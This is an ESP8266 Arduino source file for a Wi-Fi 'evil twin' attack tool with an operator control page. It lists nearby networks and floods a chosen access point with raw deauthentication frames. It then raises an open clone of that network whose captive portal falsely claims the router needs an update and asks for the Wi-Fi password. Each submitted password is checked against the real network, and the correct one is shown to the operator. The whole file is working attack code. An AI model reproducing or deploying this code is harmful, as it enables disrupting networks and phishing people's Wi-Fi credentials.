#include <Arduino.h>
#include <ESP8266WiFi.h>
#include <DNSServer.h>
#include <ESP8266WebServer.h>

extern "C" {
#include "user_interface.h"
}

typedef struct {
  String ssid;
  uint8_t ch;
  uint8_t bssid[6];
} _Network;

const byte DNS_PORT = 53;
IPAddress apIP(192, 168, 1, 1);
DNSServer dnsServer;
ESP8266WebServer webServer(80);

_Network _networks[16];
_Network _selectedNetwork;

String _correct = "";
String _tryPassword = "";

bool hotspot_active = false;
bool deauthing_active = false;

unsigned long now = 0;
unsigned long wifinow = 0;
unsigned long deauth_now = 0;

String bytesToStr(const uint8_t* b, uint32_t size) {
  String str;
  const char ZERO = '0';
  const char DOUBLEPOINT = ':';
  for (uint32_t i = 0; i < size; i++) {
    if (b[i] < 0x10) str += ZERO;
    str += String(b[i], HEX);
    if (i < size - 1) str += DOUBLEPOINT;
  }
  return str;
}

void clearArray() {
  for (int i = 0; i < 16; i++) {
    _Network _network;
    _networks[i] = _network;
  }
}

void performScan() {
  int n = WiFi.scanNetworks();
  clearArray();
  if (n >= 0) {
    for (int i = 0; i < n && i < 16; ++i) {
      _Network network;
      network.ssid = WiFi.SSID(i);
      for (int j = 0; j < 6; j++) {
        network.bssid[j] = WiFi.BSSID(i)[j];
      }
      network.ch = WiFi.channel(i);
      _networks[i] = network;
    }
  }
}

void handleResult() {
  String html = "";
  if (WiFi.status() != WL_CONNECTED) {
    webServer.send(200, "text/html",
      "<html><head><script>setTimeout(function(){window.location.href='/'},3000);</script>"
      "<meta name='viewport' content='initial-scale=1.0, width=device-width'></head>"
      "<body><h2>Wrong Password</h2><p>Please, try again.</p></body></html>");
    Serial.println("Wrong password tried !");
  } else {
    webServer.send(200, "text/html",
      "<html><head><meta name='viewport' content='initial-scale=1.0, width=device-width'></head>"
      "<body><h2>Good password</h2></body></html>");
    hotspot_active = false;
    dnsServer.stop();
    int n = WiFi.softAPdisconnect(true);
    Serial.println(String(n));
    WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
    WiFi.softAP("DevilTwin", "12345678");
    dnsServer.start(53, "*", IPAddress(192,168,4,1));
    _correct = "Successfully got password for: " + _selectedNetwork.ssid + " Password: " + _tryPassword;
    Serial.println("Good password was entered !");
    Serial.println(_correct);
  }
}

String htmlHeader() {
  String s;
  s  = "<!DOCTYPE html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>";
  s += "<style>";
  s += ":root{--bg:#000;--fg:#fff;--muted:#bbb;--card:#111;--border:#333;--ok:#2ecc71;--bad:#e74c3c}";
  s += "*{box-sizing:border-box;font-family:Arial,Helvetica,sans-serif}";
  s += "body{margin:0;background:var(--bg);color:var(--fg)}";
  s += ".wrap{min-height:100dvh;display:flex;flex-direction:column}";
  s += "header{padding:20px 16px;text-align:center;border-bottom:1px solid var(--border);background:#000;position:sticky;top:0;z-index:5}";
  s += "header h1{margin:0;font-size:24px;letter-spacing:2px;text-transform:uppercase}";
  s += ".content{max-width:900px;width:100%;margin:24px auto 96px;padding:0 16px}";
  s += ".card{background:var(--card);border:1px solid var(--border);border-radius:12px;padding:16px;box-shadow:0 2px 8px rgba(0,0,0,.4)}";
  s += "table{width:100%;border-collapse:separate;border-spacing:0;overflow:hidden;border-radius:10px;border:1px solid var(--border)}";
  s += "th,td{text-align:left;padding:12px 14px;border-bottom:1px solid var(--border)}";
  s += "th{background:#0c0c0c;color:var(--fg);position:sticky;top:60px}";
  s += "tr:nth-child(even){background:#0a0a0a}";
  s += "tr:nth-child(odd){background:#050505}";
  s += ".btn{appearance:none;border:1px solid var(--border);padding:10px 14px;border-radius:8px;background:#111;color:#fff;cursor:pointer;transition:all .2s ease;font-weight:600}";
  s += ".btn:hover{transform:translateY(-1px)}";
  s += ".btn.select{background:#111}";
  s += ".btn.selected{background:#1b1b1b;border-color:#1f1f1f}";
  s += ".btn-ctrl{min-width:160px}";
  s += ".btn-green{background:var(--ok);border-color:#26b863;color:#000}";
  s += ".btn-red{background:var(--bad);border-color:#c0392b;color:#000}";
  s += ".muted{color:var(--muted)}";
  s += ".bottom-bar{position:fixed;left:50%;bottom:16px;transform:translateX(-50%);z-index:10;display:flex;gap:12px;align-items:center;justify-content:center;padding:10px 12px;background:#0b0b0b;border:1px solid var(--border);border-radius:12px;box-shadow:0 6px 24px rgba(0,0,0,.6)}";
  s += ".spacer{height:64px}";
  s += "</style></head><body><div class='wrap'><header><h1>twinsss</h1></header><div class='content'><div class='card'>";
  return s;
}

String htmlFooter() {
  return "</div></div></div></body></html>";
}

void renderTable(String &out) {
  out += "<div class='muted' style='margin-bottom:12px'>Select a network, then use controls below.</div>";
  out += "<table><tr><th>SSID</th><th>BSSID</th><th>Channel</th><th>Select</th></tr>";
  for (int i = 0; i < 16; ++i) {
    if (_networks[i].ssid == "") break;
    out += "<tr>";
    out += "<td>" + _networks[i].ssid + "</td>";
    out += "<td>" + bytesToStr(_networks[i].bssid, 6) + "</td>";
    out += "<td>" + String(_networks[i].ch) + "</td>";
    out += "<td><form method='post' action='/?ap=" + bytesToStr(_networks[i].bssid, 6) + "'>";
    if (bytesToStr(_selectedNetwork.bssid, 6) == bytesToStr(_networks[i].bssid, 6)) {
      out += "<button class='btn select selected'>Selected</button>";
    } else {
      out += "<button class='btn select'>Select</button>";
    }
    out += "</form></td>";
    out += "</tr>";
  }
  out += "</table>";
}

void renderBottomBar(String &out) {
  String deauthClass = deauthing_active ? "btn btn-ctrl btn-red" : "btn btn-ctrl btn-green";
  String deauthText  = deauthing_active ? "Stop deauthing" : "Start deauthing";
  String deauthAction= deauthing_active ? "stop" : "start";

  String evilClass   = hotspot_active ? "btn btn-ctrl btn-red" : "btn btn-ctrl btn-green";
  String evilText    = hotspot_active ? "Stop EvilTwin" : "Start EvilTwin";
  String evilAction  = hotspot_active ? "stop" : "start";

  String disabledSel = (_selectedNetwork.ssid == "") ? " disabled" : "";

  out += "<div class='spacer'></div>";
  out += "<div class='bottom-bar'>";

  out += "<form method='post' action='/?deauth=" + deauthAction + "'>";
  out += "<button class='" + deauthClass + "'" + disabledSel + ">" + deauthText + "</button>";
  out += "</form>";

  out += "<form method='post' action='/?hotspot=" + evilAction + "'>";
  out += "<button class='" + evilClass + "'" + disabledSel + ">" + evilText + "</button>";
  out += "</form>";

  out += "</div>";
}

void handleIndex() {
  if (webServer.hasArg("ap")) {
    for (int i = 0; i < 16; i++) {
      if (bytesToStr(_networks[i].bssid, 6) == webServer.arg("ap")) {
        _selectedNetwork = _networks[i];
      }
    }
  }

  if (webServer.hasArg("deauth")) {
    if (webServer.arg("deauth") == "start") {
      deauthing_active = true;
    } else if (webServer.arg("deauth") == "stop") {
      deauthing_active = false;
    }
  }

  if (webServer.hasArg("hotspot")) {
    if (webServer.arg("hotspot") == "start") {
      hotspot_active = true;
      dnsServer.stop();
      int n = WiFi.softAPdisconnect(true);
      Serial.println(String(n));
      WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
      WiFi.softAP(_selectedNetwork.ssid.c_str());
      dnsServer.start(53, "*", IPAddress(192,168,4,1));
    } else if (webServer.arg("hotspot") == "stop") {
      hotspot_active = false;
      dnsServer.stop();
      int n = WiFi.softAPdisconnect(true);
      Serial.println(String(n));
      WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
      WiFi.softAP("DevilTwin", "12345678");
      dnsServer.start(53, "*", IPAddress(192,168,4,1));
    }
    // fall through to render UI after state change unless password flow takes over
  }

  if (hotspot_active == false) {
    String _html = htmlHeader();
    renderTable(_html);

    if (_correct != "") {
      _html += "</br><h3>" + _correct + "</h3>";
    }

    renderBottomBar(_html);
    _html += htmlFooter();
    webServer.send(200, "text/html", _html);
  } else {
    if (webServer.hasArg("password")) {
      _tryPassword = webServer.arg("password");
      WiFi.disconnect();
      WiFi.begin(_selectedNetwork.ssid.c_str(), webServer.arg("password").c_str(), _selectedNetwork.ch, _selectedNetwork.bssid);
      webServer.send(200, "text/html",
        "<!DOCTYPE html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>"
        "<script>setTimeout(function(){window.location.href='/result'},15000);</script></head>"
        "<body><h2>Updating, please wait...</h2></body></html>");
    } else {
      webServer.send(200, "text/html",
        "<!DOCTYPE html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'></head>"
        "<body><h2>Router '" + _selectedNetwork.ssid + "' needs to be updated</h2>"
        "<form action='/' method='get'>"
        "<label for='password'>Password:</label><br>"
        "<input type='text' id='password' name='password' value='' minlength='8'><br>"
        "<input type='submit' value='Submit'>"
        "</form></body></html>");
    }
  }
}

void handleAdmin() {
  // Same UI as index with current state
  if (webServer.hasArg("ap")) {
    for (int i = 0; i < 16; i++) {
      if (bytesToStr(_networks[i].bssid, 6) == webServer.arg("ap")) {
        _selectedNetwork = _networks[i];
      }
    }
  }

  if (webServer.hasArg("deauth")) {
    if (webServer.arg("deauth") == "start") {
      deauthing_active = true;
    } else if (webServer.arg("deauth") == "stop") {
      deauthing_active = false;
    }
  }

  if (webServer.hasArg("hotspot")) {
    if (webServer.arg("hotspot") == "start") {
      hotspot_active = true;
      dnsServer.stop();
      int n = WiFi.softAPdisconnect(true);
      Serial.println(String(n));
      WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
      WiFi.softAP(_selectedNetwork.ssid.c_str());
      dnsServer.start(53, "*", IPAddress(192,168,4,1));
    } else if (webServer.arg("hotspot") == "stop") {
      hotspot_active = false;
      dnsServer.stop();
      int n = WiFi.softAPdisconnect(true);
      Serial.println(String(n));
      WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
      WiFi.softAP("DevilTwin", "12345678");
      dnsServer.start(53, "*", IPAddress(192,168,4,1));
    }
  }

  String _html = htmlHeader();
  renderTable(_html);
  if (_correct != "") {
    _html += "</br><h3>" + _correct + "</h3>";
  }
  renderBottomBar(_html);
  _html += htmlFooter();
  webServer.send(200, "text/html", _html);
}

void setup() {
  Serial.begin(115200);
  WiFi.mode(WIFI_AP_STA);
  wifi_promiscuous_enable(1);
  WiFi.softAPConfig(IPAddress(192,168,4,1), IPAddress(192,168,4,1), IPAddress(255,255,255,0));
  WiFi.softAP("DevilTwin", "12345678");
  dnsServer.start(53, "*", IPAddress(192,168,4,1));

  webServer.on("/", handleIndex);
  webServer.on("/result", handleResult);
  webServer.on("/admin", handleAdmin);
  webServer.onNotFound(handleIndex);
  webServer.begin();
}

void loop() {
  dnsServer.processNextRequest();
  webServer.handleClient();

  if (deauthing_active && millis() - deauth_now >= 1000) {
    wifi_set_channel(_selectedNetwork.ch);

    uint8_t deauthPacket[26] = {
      0xC0, 0x00, 0x00, 0x00,
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
      0xFF, 0xFF, 0xFF, 0xFF,
      0xFF, 0x00, 0x00, 0x01, 0x00
    };

    memcpy(&deauthPacket[10], _selectedNetwork.bssid, 6);
    memcpy(&deauthPacket[16], _selectedNetwork.bssid, 6);
    deauthPacket[24] = 1;

    Serial.println(bytesToStr(deauthPacket, 26));
    deauthPacket[0] = 0xC0;
    Serial.println(wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0));
    Serial.println(bytesToStr(deauthPacket, 26));
    deauthPacket[0] = 0xA0;
    Serial.println(wifi_send_pkt_freedom(deauthPacket, sizeof(deauthPacket), 0));

    deauth_now = millis();
  }

  if (millis() - now >= 15000) {
    performScan();
    now = millis();
  }

  if (millis() - wifinow >= 2000) {
    if (WiFi.status() != WL_CONNECTED) {
      Serial.println("BAD");
    } else {
      Serial.println("GOOD");
    }
    wifinow = millis();
  }
}
